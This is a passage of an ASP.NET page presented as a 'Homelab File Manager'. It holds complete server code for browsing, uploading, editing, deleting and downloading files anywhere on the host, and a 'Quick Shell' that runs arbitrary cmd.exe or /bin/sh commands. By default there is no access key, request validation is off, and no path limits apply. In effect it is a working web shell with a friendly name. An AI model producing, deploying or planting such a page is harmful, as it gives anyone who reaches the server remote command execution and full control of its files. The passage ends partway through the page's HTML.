<%@ Page Language="C#" ValidateRequest="false" EnableViewState="false" %>
<%@ Assembly Name="System.IO.Compression, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" %>
<%@ Assembly Name="System.IO.Compression.FileSystem, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.IO.Compression" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Linq" %>
<%@ Import Namespace="System.Web" %>

<script runat="server">
    // =========================================================================
    // CONFIGURATION
    // =========================================================================
    // Leave empty ("") for instant unrestricted access, or set a password/PIN
    // if your homelab is reachable over a network.
    private const string ACCESS_KEY = "";
    private const bool ENABLE_TERMINAL = true;

    // =========================================================================
    // STATE VARIABLES
    // =========================================================================
    protected string CurrentPath = "";
    protected string StatusMsg = "";
    protected string StatusType = "info"; // info, success, error
    protected string EditFilePath = "";
    protected string EditFileContent = "";
    protected string CmdOutput = "";
    protected string LastCmd = "";
    protected bool IsAuthenticated = true;

    protected void Page_Load(object sender, EventArgs e)
    {
        Response.ContentEncoding = Encoding.UTF8;

        // 1. Optional Access Key Gate
        if (!string.IsNullOrEmpty(ACCESS_KEY))
        {
            HttpCookie authCookie = Request.Cookies["fm_auth"];
            string formKey = Request.Form["access_key"];
            if (Request.Form["action"] == "logout")
            {
                HttpCookie clear = new HttpCookie("fm_auth", "");
                clear.Expires = DateTime.Now.AddDays(-1);
                Response.Cookies.Add(clear);
                IsAuthenticated = false;
                return;
            }
            if (!string.IsNullOrEmpty(formKey))
            {
                if (formKey == ACCESS_KEY)
                {
                    HttpCookie c = new HttpCookie("fm_auth", ComputeSimpleHash(ACCESS_KEY));
                    c.HttpOnly = true;
                    Response.Cookies.Add(c);
                    IsAuthenticated = true;
                }
                else
                {
                    IsAuthenticated = false;
                    StatusMsg = "Invalid access key.";
                    StatusType = "error";
                    return;
                }
            }
            else if (authCookie == null || authCookie.Value != ComputeSimpleHash(ACCESS_KEY))
            {
                IsAuthenticated = false;
                return;
            }
        }

        // 2. Direct File Download (?dl=...)
        string dlPath = Request.QueryString["dl"];
        if (!string.IsNullOrEmpty(dlPath))
        {
            HandleDownload(dlPath);
            return;
        }

        // 3. Inline Raw/Media Preview (?view=...)
        string viewPath = Request.QueryString["view"];
        if (!string.IsNullOrEmpty(viewPath))
        {
            HandleInlineView(viewPath);
            return;
        }

        // 4. Resolve Current Directory (Unrestricted)
        string reqPath = Request.Form["current_path"];
        if (string.IsNullOrEmpty(reqPath))
        {
            reqPath = Request.QueryString["path"];
        }
        if (string.IsNullOrEmpty(reqPath))
        {
            reqPath = Server.MapPath(".");
        }

        try
        {
            CurrentPath = NormalizeDirPath(reqPath);
            if (!Directory.Exists(CurrentPath))
            {
                StatusMsg = "Directory not found: " + CurrentPath;
                StatusType = "error";
                CurrentPath = NormalizeDirPath(Server.MapPath("."));
            }
        }
        catch (Exception ex)
        {
            StatusMsg = "Path error: " + ex.Message;
            StatusType = "error";
            CurrentPath = NormalizeDirPath(Server.MapPath("."));
        }

        // 5. Handle POST Actions
        if (Request.HttpMethod == "POST")
        {
            HandlePostAction();
        }

        // 6. Check if Editor is Open (?edit=...)
        string editQuery = Request.QueryString["edit"];
        if (!string.IsNullOrEmpty(editQuery))
        {
            LoadFileForEdit(editQuery);
        }
    }

    private void HandlePostAction()
    {
        string action = Request.Form["action"] ?? "";
        try
        {
            if (action == "upload")
            {
                int count = 0;
                for (int i = 0; i < Request.Files.Count; i++)
                {
                    HttpPostedFile file = Request.Files[i];
                    if (file != null && file.ContentLength > 0 && !string.IsNullOrEmpty(file.FileName))
                    {
                        string fileName = Path.GetFileName(file.FileName);
                        string dest = Path.Combine(CurrentPath, fileName);
                        file.SaveAs(dest);
                        count++;
                    }
                }
                SetStatus(count > 0 ? ("Uploaded " + count + " file(s).") : "No files selected.", count > 0 ? "success" : "info");
            }
            else if (action == "new_folder")
            {
                string name = (Request.Form["item_name"] ?? "").Trim();
                if (!string.IsNullOrEmpty(name))
                {
                    string target = Path.Combine(CurrentPath, name);
                    Directory.CreateDirectory(target);
                    SetStatus("Folder created: " + name, "success");
                }
            }
            else if (action == "new_file")
            {
                string name = (Request.Form["item_name"] ?? "").Trim();
                if (!string.IsNullOrEmpty(name))
                {
                    string target = Path.Combine(CurrentPath, name);
                    if (!File.Exists(target))
                    {
                        File.WriteAllText(target, "", Encoding.UTF8);
                        SetStatus("File created: " + name, "success");
                    }
                    else
                    {
                        SetStatus("File already exists: " + name, "error");
                    }
                }
            }
            else if (action == "rename")
            {
                string oldPath = Request.Form["target_path"];
                string newName = (Request.Form["new_name"] ?? "").Trim();
                if (!string.IsNullOrEmpty(oldPath) && !string.IsNullOrEmpty(newName))
                {
                    string parent = Path.GetDirectoryName(oldPath.TrimEnd('\\', '/'));
                    string newPath = Path.Combine(parent, newName);
                    if (Directory.Exists(oldPath))
                    {
                        Directory.Move(oldPath, newPath);
                        SetStatus("Renamed folder to: " + newName, "success");
                    }
                    else if (File.Exists(oldPath))
                    {
                        File.Move(oldPath, newPath);
                        SetStatus("Renamed file to: " + newName, "success");
                    }
                }
            }
            else if (action == "delete_single")
            {
                string target = Request.Form["target_path"];
                DeleteEntry(target);
                SetStatus("Deleted: " + Path.GetFileName(target.TrimEnd('\\', '/')), "success");
            }
            else if (action == "bulk_delete")
            {
                string[] items = Request.Form.GetValues("selected_items");
                if (items != null && items.Length > 0)
                {
                    foreach (string item in items)
                    {
                        DeleteEntry(item);
                    }
                    SetStatus("Deleted " + items.Length + " item(s).", "success");
                }
            }
            else if (action == "bulk_zip")
            {
                string[] items = Request.Form.GetValues("selected_items");
                string zipName = (Request.Form["zip_name"] ?? "archive.zip").Trim();
                if (!zipName.EndsWith(".zip", StringComparison.OrdinalIgnoreCase))
                {
                    zipName += ".zip";
                }
                if (items != null && items.Length > 0)
                {
                    string zipDest = Path.Combine(CurrentPath, zipName);
                    if (File.Exists(zipDest)) File.Delete(zipDest);

                    using (FileStream fs = new FileStream(zipDest, FileMode.Create))
                    using (ZipArchive archive = new ZipArchive(fs, ZipArchiveMode.Create))
                    {
                        foreach (string item in items)
                        {
                            if (File.Exists(item))
                            {
                                archive.CreateEntryFromFile(item, Path.GetFileName(item));
                            }
                            else if (Directory.Exists(item))
                            {
                                AddDirectoryToZip(archive, item, Path.GetFileName(item.TrimEnd('\\', '/')));
                            }
                        }
                    }
                    SetStatus("Created archive: " + zipName, "success");
                }
            }
            else if (action == "unzip")
            {
                string zipPath = Request.Form["target_path"];
                if (File.Exists(zipPath))
                {
                    string extractDir = Path.Combine(CurrentPath, Path.GetFileNameWithoutExtension(zipPath));
                    if (!Directory.Exists(extractDir)) Directory.CreateDirectory(extractDir);
                    ZipFile.ExtractToDirectory(zipPath, extractDir);
                    SetStatus("Extracted to: " + Path.GetFileName(extractDir), "success");
                }
            }
            else if (action == "clip_copy" || action == "clip_cut")
            {
                string[] items = Request.Form.GetValues("selected_items");
                if (items != null && items.Length > 0)
                {
                    string mode = (action == "clip_cut") ? "cut" : "copy";
                    string joined = Convert.ToBase64String(Encoding.UTF8.GetBytes(string.Join("|", items)));
                    Response.Cookies.Add(new HttpCookie("fm_clip_mode", mode));
                    Response.Cookies.Add(new HttpCookie("fm_clip_data", joined));
                    SetStatus((mode == "cut" ? "Cut " : "Copied ") + items.Length + " item(s) to clipboard.", "info");
                }
            }
            else if (action == "paste")
            {
                HttpCookie modeCookie = Request.Cookies["fm_clip_mode"];
                HttpCookie dataCookie = Request.Cookies["fm_clip_data"];
                if (modeCookie != null && dataCookie != null && !string.IsNullOrEmpty(dataCookie.Value))
                {
                    string mode = modeCookie.Value;
                    string raw = Encoding.UTF8.GetString(Convert.FromBase64String(dataCookie.Value));
                    string[] paths = raw.Split(new char[] { '|' }, StringSplitOptions.RemoveEmptyEntries);
                    int count = 0;

                    foreach (string src in paths)
                    {
                        string name = Path.GetFileName(src.TrimEnd('\\', '/'));
                        string dst = GetUniquePath(Path.Combine(CurrentPath, name));

                        if (File.Exists(src))
                        {
                            if (mode == "cut") File.Move(src, dst);
                            else File.Copy(src, dst);
                            count++;
                        }
                        else if (Directory.Exists(src))
                        {
                            if (mode == "cut") Directory.Move(src, dst);
                            else CopyDirectoryRecursive(src, dst);
                            count++;
                        }
                    }

                    if (mode == "cut")
                    {
                        HttpCookie clear1 = new HttpCookie("fm_clip_mode", "");
                        clear1.Expires = DateTime.Now.AddDays(-1);
                        HttpCookie clear2 = new HttpCookie("fm_clip_data", "");
                        clear2.Expires = DateTime.Now.AddDays(-1);
                        Response.Cookies.Add(clear1);
                        Response.Cookies.Add(clear2);
                    }
                    SetStatus("Pasted " + count + " item(s).", "success");
                }
            }
            else if (action == "save_file")
            {
                string target = Request.Form["edit_target"];
                string content = Request.Form["file_content"] ?? "";
                if (!string.IsNullOrEmpty(target))
                {
                    File.WriteAllText(target, content, new UTF8Encoding(false));
                    SetStatus("Saved: " + Path.GetFileName(target), "success");
                }
            }
            else if (action == "run_cmd" && ENABLE_TERMINAL)
            {
                LastCmd = Request.Form["shell_cmd"] ?? "";
                if (!string.IsNullOrWhiteSpace(LastCmd))
                {
                    CmdOutput = ExecuteShellCommand(LastCmd, CurrentPath);
                }
            }
        }
        catch (Exception ex)
        {
            SetStatus("Error: " + ex.Message, "error");
        }
    }

    // =========================================================================
    // HELPER METHODS
    // =========================================================================
    private void SetStatus(string msg, string type)
    {
        StatusMsg = msg;
        StatusType = type;
    }

    private string NormalizeDirPath(string path)
    {
        string full = Path.GetFullPath(path);
        if (full.Length == 2 && full[1] == ':') full += "\\";
        return full;
    }

    private void DeleteEntry(string path)
    {
        if (File.Exists(path))
        {
            File.SetAttributes(path, FileAttributes.Normal);
            File.Delete(path);
        }
        else if (Directory.Exists(path))
        {
            Directory.Delete(path, true);
        }
    }

    private void AddDirectoryToZip(ZipArchive archive, string sourceDir, string entryPrefix)
    {
        string[] files = Directory.GetFiles(sourceDir);
        foreach (string file in files)
        {
            archive.CreateEntryFromFile(file, entryPrefix + "/" + Path.GetFileName(file));
        }
        string[] dirs = Directory.GetDirectories(sourceDir);
        foreach (string dir in dirs)
        {
            AddDirectoryToZip(archive, dir, entryPrefix + "/" + Path.GetFileName(dir));
        }
    }

    private void CopyDirectoryRecursive(string sourceDir, string destDir)
    {
        Directory.CreateDirectory(destDir);
        foreach (string file in Directory.GetFiles(sourceDir))
        {
            File.Copy(file, Path.Combine(destDir, Path.GetFileName(file)));
        }
        foreach (string dir in Directory.GetDirectories(sourceDir))
        {
            CopyDirectoryRecursive(dir, Path.Combine(destDir, Path.GetFileName(dir)));
        }
    }

    private string GetUniquePath(string path)
    {
        if (!File.Exists(path) && !Directory.Exists(path)) return path;
        string dir = Path.GetDirectoryName(path);
        string name = Path.GetFileNameWithoutExtension(path);
        string ext = Path.GetExtension(path);
        int counter = 1;
        string candidate;
        do
        {
            candidate = Path.Combine(dir, name + "_copy" + counter + ext);
            counter++;
        } while (File.Exists(candidate) || Directory.Exists(candidate));
        return candidate;
    }

    private void LoadFileForEdit(string filePath)
    {
        try
        {
            if (File.Exists(filePath))
            {
                FileInfo fi = new FileInfo(filePath);
                if (fi.Length > 5 * 1024 * 1024)
                {
                    SetStatus("File is larger than 5 MB; download it instead of editing inline.", "error");
                    return;
                }
                EditFilePath = filePath;
                EditFileContent = File.ReadAllText(filePath, Encoding.UTF8);
            }
        }
        catch (Exception ex)
        {
            SetStatus("Cannot open file: " + ex.Message, "error");
        }
    }

    private void HandleDownload(string filePath)
    {
        try
        {
            if (!File.Exists(filePath))
            {
                Response.StatusCode = 404;
                Response.Write("File not found.");
                Response.End();
                return;
            }
            FileInfo fi = new FileInfo(filePath);
            Response.Clear();
            Response.ContentType = "application/octet-stream";
            Response.AddHeader("Content-Disposition", "attachment; filename=\"" + fi.Name + "\"");
            Response.AddHeader("Content-Length", fi.Length.ToString());
            Response.TransmitFile(fi.FullName);
            Response.End();
        }
        catch (Exception ex)
        {
            Response.Write("Download error: " + HttpUtility.HtmlEncode(ex.Message));
        }
    }

    private void HandleInlineView(string filePath)
    {
        try
        {
            if (!File.Exists(filePath))
            {
                Response.StatusCode = 404;
                Response.End();
                return;
            }
            string ext = Path.GetExtension(filePath).ToLowerInvariant();
            string mime = "text/plain";
            if (ext == ".png") mime = "image/png";
            else if (ext == ".jpg" || ext == ".jpeg") mime = "image/jpeg";
            else if (ext == ".gif") mime = "image/gif";
            else if (ext == ".webp") mime = "image/webp";
            else if (ext == ".svg") mime = "image/svg+xml";
            else if (ext == ".pdf") mime = "application/pdf";
            else if (ext == ".mp4") mime = "video/mp4";

            Response.Clear();
            Response.ContentType = mime;
            Response.TransmitFile(filePath);
            Response.End();
        }
        catch { }
    }

    private string ExecuteShellCommand(string command, string workingDir)
    {
        try
        {
            bool isWin = Path.DirectorySeparatorChar == '\\';
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = isWin ? "cmd.exe" : "/bin/sh";
            psi.Arguments = isWin ? ("/c " + command) : ("-c \"" + command.Replace("\"", "\\\"") + "\"");
            psi.WorkingDirectory = workingDir;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;

            using (Process proc = Process.Start(psi))
            {
                string stdout = proc.StandardOutput.ReadToEnd();
                string stderr = proc.StandardError.ReadToEnd();
                proc.WaitForExit(15000);
                return stdout + (string.IsNullOrEmpty(stderr) ? "" : ("\n[STDERR]\n" + stderr));
            }
        }
        catch (Exception ex)
        {
            return "Execution failed: " + ex.Message;
        }
    }

    protected string FormatSize(long bytes)
    {
        string[] units = { "B", "KB", "MB", "GB", "TB" };
        double size = bytes;
        int idx = 0;
        while (size >= 1024 && idx < units.Length - 1)
        {
            size /= 1024;
            idx++;
        }
        return idx == 0 ? (bytes + " B") : string.Format("{0:0.##} {1}", size, units[idx]);
    }

    protected bool IsImageFile(string ext)
    {
        string[] imgs = { ".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".bmp" };
        return imgs.Contains(ext.ToLowerInvariant());
    }

    protected bool HasClipboardItems()
    {
        HttpCookie dataCookie = Request.Cookies["fm_clip_data"];
        return dataCookie != null && !string.IsNullOrEmpty(dataCookie.Value);
    }

    protected int GetClipboardCount()
    {
        try
        {
            HttpCookie dataCookie = Request.Cookies["fm_clip_data"];
            if (dataCookie == null || string.IsNullOrEmpty(dataCookie.Value)) return 0;
            string raw = Encoding.UTF8.GetString(Convert.FromBase64String(dataCookie.Value));
            return raw.Split(new char[] { '|' }, StringSplitOptions.RemoveEmptyEntries).Length;
        }
        catch { return 0; }
    }

    private string ComputeSimpleHash(string input)
    {
        using (var sha = System.Security.Cryptography.SHA256.Create())
        {
            byte[] bytes = sha.ComputeHash(Encoding.UTF8.GetBytes(input + "_homelab_salt"));
            return Convert.ToBase64String(bytes);
        }
    }
</script>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Homelab File Manager</title>
    <style>
        :root {
            --bg: #0b1120;
            --surface: #111827;
            --surface-2: #1f2937;
            --border: #374151;
            --text: #f3f4f6;
            --muted: #9ca3af;
            --accent: #38bdf8;
            --accent-hover: #0284c7;
            --danger: #ef4444;
            --success: #10b981;
            --warning: #f59e0b;
            --mono: 'Consolas', 'Cascadia Code', 'Courier New', monospace;
        }
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            background: var(--bg);
            color: var(--text);
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            font-size: 14px;
            line-height: 1.5;
        }
        a { color: var(--accent); text-decoration: none; }
        a:hover { text-decoration: underline; }
        .container { max-width: 1400px; margin: 0 auto; padding: 16px; }

        /* Top Bar */
        .topbar {
            display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center;
            background: var(--surface); border: 1px solid var(--border); border-radius: 8px;
            padding: 12px 16px; margin-bottom: 12px; gap: 12px;
        }
        .brand { display: flex; align-items: center; gap: 10px; font-weight: 700; font-size: 16px; }
        .brand span.badge {
            background: rgba(56, 189, 248, 0.15); color: var(--accent);
            border: 1px solid rgba(56, 189, 248, 0.3); font-size: 11px;
            padding: 2px 8px; border-radius: 999px; font-family: var(--mono);
        }
        .sysinfo { font-family: var(--mono); font-size: 12px; color: var(--muted); display: flex; gap: 14px; flex-wrap: wrap; }

        /* Drives & Path Bar */
        .nav-card {
            background: var(--surface); border: 1px solid var(--border); border-radius: 8px;
            padding: 12px 16px; margin-bottom: 12px;
        }
        .drives { display: flex; flex-wrap: wrap; gap: 8px; margin-bottom: 10px; }
        .drive-pill {
            background: var(--surface-2); border: 1px solid var(--border); color: var(--text);
            padding: 4px 10px; border-radius: 6px; font-family: var(--mono); font-size: 12px;
            display: inline-flex; align-items: center; gap: 6px;
        }
        .drive-pill:hover { border-color: var(--accent); text-decoration: none; }
        .path-form { display: flex; gap: 8px; }
        .path-input {
            flex: 1; background: var(--bg); border: 1px solid var(--border); color: var(--text);
            padding: 8px 12px; border-radius: 6px; font-family: var(--mono); font-size: 13px;
        }
        .path-input:focus { outline: none; border-color: var(--accent); }
        .breadcrumbs { margin-top: 8px; font-family: var(--mono); font-size: 12px; color: var(--muted); word-break: break-all; }
        .breadcrumbs a { color: var(--text); }
        .breadcrumbs a:hover { color: var(--accent); }

        /* Buttons */
        .btn {
            background: var(--surface-2); border: 1px solid var(--border); color: var(--text);
            padding: 7px 12px; border-radius: 6px; cursor: pointer; font-size: 13px;
            display: inline-flex; align-items: center; gap: 6px; font-weight: 500;
            transition: background 0.15s, border-color 0.15s;
        }
        .btn:hover { background: #2d3748; border-color: #4b5563; text-decoration: none; }
        .btn-primary { background: var(--accent); color: #0b1120; border-color: var(--accent); font-weight: 600; }
        .btn-primary:hover { background: var(--accent-hover); color: #fff; border-color: var(--accent-hover); }
        .btn-danger { background: rgba(239, 68, 68, 0.15); border-color: rgba(239, 68, 68, 0.4); color: #fca5a5; }
        .btn-danger:hover { background: var(--danger); color: #fff; }
        .btn-sm { padding: 4px 8px; font-size: 12px; }

        /* Toolbar */
        .toolbar {
            display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center;
            gap: 10px; margin-bottom: 12px;
        }
        .toolbar-group { display: flex; flex-wrap: wrap; gap: 8px; align-items: center; }
        .search-box {
            background: var(--surface); border: 1px solid var(--border); color: var(--text);
            padding: 7px 12px; border-radius: 6px; width: 220px; font-size: 13px;
        }

        /* Alerts */
        .alert {
            padding: 10px 14px; border-radius: 6px; margin-bottom: 12px; font-size: 13px;
            border: 1px solid var(--border); background: var(--surface-2);
        }
        .alert-success { background: rgba(16, 185, 129, 0.15); border-color: rgba(16, 185, 129, 0.4); color: #6ee7b7; }
        .alert-error { background: rgba(239, 68, 68, 0.15); border-color: rgba(239, 68, 68, 0.4); color: #fca5a5; }

        /* File Table */
        .table-wrap {
            background: var(--surface); border: 1px solid var(--border); border-radius: 8px; overflow-x: auto;
        }
        table { width: 100%; border-collapse: collapse; text-align: left; }
        th {
            background: var(--surface-2); color: var(--muted); font-size: 12px; text-transform: uppercase;
            letter-spacing: 0.04em; padding: 10px 12px; border-bottom: 1px solid var(--border);
        }
        td { padding: 9px 12px; border-bottom: 1px solid rgba(55, 65, 81, 0.5); vertical-align: middle; }
        tr:hover td { background: rgba(255, 255, 255, 0.02); }
        .item-name { display: flex; align-items: center; gap: 8px; font-weight: 500; }
        .item-name a { color: var(--text); }
        .item-name a:hover { color: var(--accent); }
        .folder-link { color: #fbbf24 !important; font-weight: 600; }
        .mono { font-family: var(--mono); font-size: 12px; color: var(--muted); }
        .actions-cell { white-space: nowrap; display: flex; gap: 5px; }
        .attr-badge {
            font-family: var(--mono); font-size: 10px; padding: 1px 5px; border-radius: 4px;
            background: var(--surface-2); color: var(--muted); border: 1px solid var(--border);
        }

        /* Bulk Bar */
        .bulk-bar {
            display: none; background: #1e293b; border: 1px solid var(--accent);
            border-radius: 8px; padding: 10px 14px; margin-bottom: 12px;
            justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 10px;
        }
        .bulk-bar.active { display: flex; }

        /* Editor & Terminal Panels */
        .panel {
            background: var(--surface); border: 1px solid var(--border); border-radius: 8px;
            padding: 16px; margin-bottom: 14px;
        }
        .panel-header {
            display: flex; justify-content: space-between; align-items: center;
            margin-bottom: 10px; padding-bottom: 8px; border-bottom: 1px solid var(--border);
        }
        textarea.code-editor {
            width: 100%; min-height: 440px; background: var(--bg); color: #e5e7eb;
            border: 1px solid var(--border); border-radius: 6px; padding: 12px;
            font-family: var(--mono); font-size: 13px; line-height: 1.5; tab-size: 4; resize: vertical;
        }
        pre.terminal-out {
            background: #000; color: #34d399; padding: 12px; border-radius: 6px;
            font-family: var(--mono); font-size: 12px; max-height: 300px; overflow: auto;
            margin-top: 10px; white-space: pre-wrap;
        }

        /* Modals */
        .modal-backdrop {
            display: none; position: fixed; inset: 0; background: rgba(0, 0, 0, 0.7);
            z-index: 100; align-items: center; justify-content: center; padding: 16px;
        }
        .modal-backdrop.open { display: flex; }
        .modal {
            background: var(--surface); border: 1px solid var(--border); border-radius: 8px;
            width: 100%; max-width: 460px; padding: 20px;
        }
        .modal h3 { margin-bottom: 12px; font-size: 16px; }
        .modal-footer { display: flex; justify-content: flex-end; gap: 8px; margin-top: 16px; }
        .preview-img { max-width: 100%; max-height: 70vh; border-radius: 6px; display: block; margin: 0 auto; }
    </style>
</head>
<body>
<div class="container">

<% if (!IsAuthenticated) { %>
    <div style="max-width:380px; margin:100px auto;" class="panel">
        <h3 style="margin-bottom:12px;">Homelab File Manager</h3>
        <% if (!string.IsNullOrEmpty(StatusMsg)) { %>
            <div class="alert alert-error"><%= HttpUtility.HtmlEncode(StatusMsg) %></div>
        <% } %>
        <form method="post">
            <input type="password" name="access_key" class="path-input" style="width:100%; margin-bottom:12px;" placeholder="Enter Access Key..." autofocus />
            <button type="submit" class="btn btn-primary" style="width:100%; justify-content:center;">Unlock</button>
        </form>
    </div>
<% } else { %>

    <!-- TOP BAR -->
    <div class="topbar">
        <div class="brand">
            <svg width="20" height="20" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 24"><path d="M3 7v10a2 2 0 002 2h14a2 2 0 002-2V9a2 2 0 00-2-2h-6l-2-2H5a2 2 0 00-2 2z"/></svg>
            <span>Homelab File Manager</span>
            <span class="badge">UNRESTRICTED</span>
        </div>
        <div class="sysinfo">
            <span>Host: <strong><%= HttpUtility.HtmlEncode(Environment.MachineName) %></strong></span>
            <span>User: <strong><%= HttpUtility.HtmlEncode(Environment.UserName) %></strong></span>
            <span>OS: <strong><%= HttpUtility.HtmlEncode(Environment.OSVersion.Platform.ToString()) %></strong></span>
            <% if (!string.IsNullOrEmpty(ACCESS_KEY)) { %>
                <form method="post" style="display:inline;">
                    <input type="hidden" name="action" value="logout" />
                    <button type="submit" class="btn btn-sm">Lock</button>
                </form>
            <% } %>
        </div>
    </div>

    <!-- DRIVES & NAVIGATION -->
    <div class="nav-card">
        <div class="drives">
            <%
                try {
                    foreach (DriveInfo d in DriveInfo.GetDrives()) {
                        string label = d.Name;
                        string tip = d.DriveType.ToString();
                        if (d.IsReady) {
                            tip += " | Free: " + FormatSize(d.AvailableFreeSpace) + " / " + FormatSize(d.TotalSize);
                        }
            %>
                <a class="drive-pill" href="?path=<%= HttpUtility.UrlEncode(d.Name) %>" title="<%= HttpUtility.HtmlEncode(tip) %>">
                    <strong><%= HttpUtility.HtmlEncode(label) %></strong>
                    <% if (d.IsReady) { %><span style="color:var(--muted);"><%= FormatSize(d.AvailableFreeSpace) %> free</span><% } %>
                </a>
            <%
                    }
                } catch { }
            %>
            <a class="drive-pill" href="?path=<%= HttpUtility.UrlEncode(Server.MapPath(".")) %>">WebRoot</a>
        </div>

        <form method="get" class="path-form">
            <input type="text" name="path" class="path-input" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
            <button type="submit" class="btn btn-primary">Go</button>
        </form>

        <div class="breadcrumbs">
            Path:
            <%
                string[] parts = CurrentPath.Split(new char[] { Path.DirectorySeparatorChar }, StringSplitOptions.RemoveEmptyEntries);
                string accum = CurrentPath.StartsWith("\\\\") ? "\\\\" : (CurrentPath.StartsWith("/") ? "/" : "");
                for (int i = 0; i < parts.Length; i++) {
                    if (i == 0 && parts[i].EndsWith(":")) accum = parts[i] + "\\";
                    else accum = Path.Combine(accum, parts[i]);
            %>
                <a href="?path=<%= HttpUtility.UrlEncode(accum) %>"><%= HttpUtility.HtmlEncode(parts[i]) %></a> /
            <% } %>
        </div>
    </div>

    <!-- STATUS ALERT -->
    <% if (!string.IsNullOrEmpty(StatusMsg)) { %>
        <div class="alert alert-<%= StatusType %>"><%= HttpUtility.HtmlEncode(StatusMsg) %></div>
    <% } %>

    <!-- INLINE CODE / TEXT EDITOR -->
    <% if (!string.IsNullOrEmpty(EditFilePath)) { %>
        <div class="panel">
            <div class="panel-header">
                <div>
                    <strong>Editing:</strong> <span class="mono"><%= HttpUtility.HtmlEncode(EditFilePath) %></span>
                </div>
                <div style="display:flex; gap:8px;">
                    <a href="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>" class="btn btn-sm">Close Editor</a>
                </div>
            </div>
            <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>&edit=<%= HttpUtility.UrlEncode(EditFilePath) %>">
                <input type="hidden" name="action" value="save_file" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="hidden" name="edit_target" value="<%= HttpUtility.HtmlEncode(EditFilePath) %>" />
                <textarea id="codeEditor" name="file_content" class="code-editor"><%= HttpUtility.HtmlEncode(EditFileContent) %></textarea>
                <div style="margin-top:10px; display:flex; justify-content:space-between; align-items:center;">
                    <span class="mono">Tip: Press Ctrl+S to save</span>
                    <button type="submit" id="saveEditorBtn" class="btn btn-primary">Save Changes</button>
                </div>
            </form>
        </div>
    <% } %>

    <!-- QUICK TERMINAL PANEL -->
    <% if (ENABLE_TERMINAL) { %>
        <div id="terminalPanel" class="panel" style="<%= string.IsNullOrEmpty(CmdOutput) ? "display:none;" : "" %>">
            <div class="panel-header">
                <strong>Quick Shell (<%= HttpUtility.HtmlEncode(CurrentPath) %>)</strong>
                <button type="button" class="btn btn-sm" onclick="toggleTerminal()">Hide</button>
            </div>
            <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>" style="display:flex; gap:8px;">
                <input type="hidden" name="action" value="run_cmd" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="text" name="shell_cmd" class="path-input" value="<%= HttpUtility.HtmlEncode(LastCmd) %>" placeholder="Enter command (e.g., dir, ipconfig, whoami, powershell ...)..." />
                <button type="submit" class="btn btn-primary">Run</button>
            </form>
            <% if (!string.IsNullOrEmpty(CmdOutput)) { %>
                <pre class="terminal-out"><%= HttpUtility.HtmlEncode(CmdOutput) %></pre>
            <% } %>
        </div>
    <% } %>

    <!-- MAIN TOOLBAR -->
    <div class="toolbar">
        <div class="toolbar-group">
            <%
                DirectoryInfo parentDir = null;
                try { parentDir = Directory.GetParent(CurrentPath); } catch { }
                if (parentDir != null) {
            %>
                <a href="?path=<%= HttpUtility.UrlEncode(parentDir.FullName) %>" class="btn">⬆ Up</a>
            <% } %>
            <button type="button" class="btn btn-primary" onclick="openModal('uploadModal')">⬆ Upload</button>
            <button type="button" class="btn" onclick="openModal('folderModal')">+ Folder</button>
            <button type="button" class="btn" onclick="openModal('fileModal')">+ File</button>

            <% if (HasClipboardItems()) { %>
                <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>" style="display:inline;">
                    <input type="hidden" name="action" value="paste" />
                    <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                    <button type="submit" class="btn btn-primary">📋 Paste (<%= GetClipboardCount() %>)</button>
                </form>
            <% } %>

            <% if (ENABLE_TERMINAL) { %>
                <button type="button" class="btn" onclick="toggleTerminal()">&gt;_ Shell</button>
            <% } %>
            <a href="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>" class="btn">↻ Refresh</a>
        </div>

        <div class="toolbar-group">
            <input type="text" id="filterInput" class="search-box" placeholder="Filter current folder..." onkeyup="filterTable()" />
        </div>
    </div>

    <!-- BULK ACTION BAR -->
    <form id="bulkForm" method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>">
        <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
        <input type="hidden" id="bulkActionInput" name="action" value="" />
        <input type="hidden" id="bulkZipNameInput" name="zip_name" value="archive.zip" />

        <div id="bulkBar" class="bulk-bar">
            <div><strong id="selectedCount">0</strong> item(s) selected</div>
            <div style="display:flex; gap:8px; flex-wrap:wrap;">
                <button type="button" class="btn btn-sm" onclick="submitBulk('clip_copy')">Copy</button>
                <button type="button" class="btn btn-sm" onclick="submitBulk('clip_cut')">Cut</button>
                <button type="button" class="btn btn-sm" onclick="promptZip()">Zip Selected</button>
                <button type="button" class="btn btn-sm btn-danger" onclick="confirmBulkDelete()">Delete Selected</button>
            </div>
        </div>

        <!-- DIRECTORY LISTING TABLE -->
        <div class="table-wrap">
            <table id="fileTable">
                <thead>
                    <tr>
                        <th style="width:36px;"><input type="checkbox" id="selectAll" onclick="toggleAll(this)" /></th>
                        <th>Name</th>
                        <th style="width:110px;">Size</th>
                        <th style="width:165px;">Modified</th>
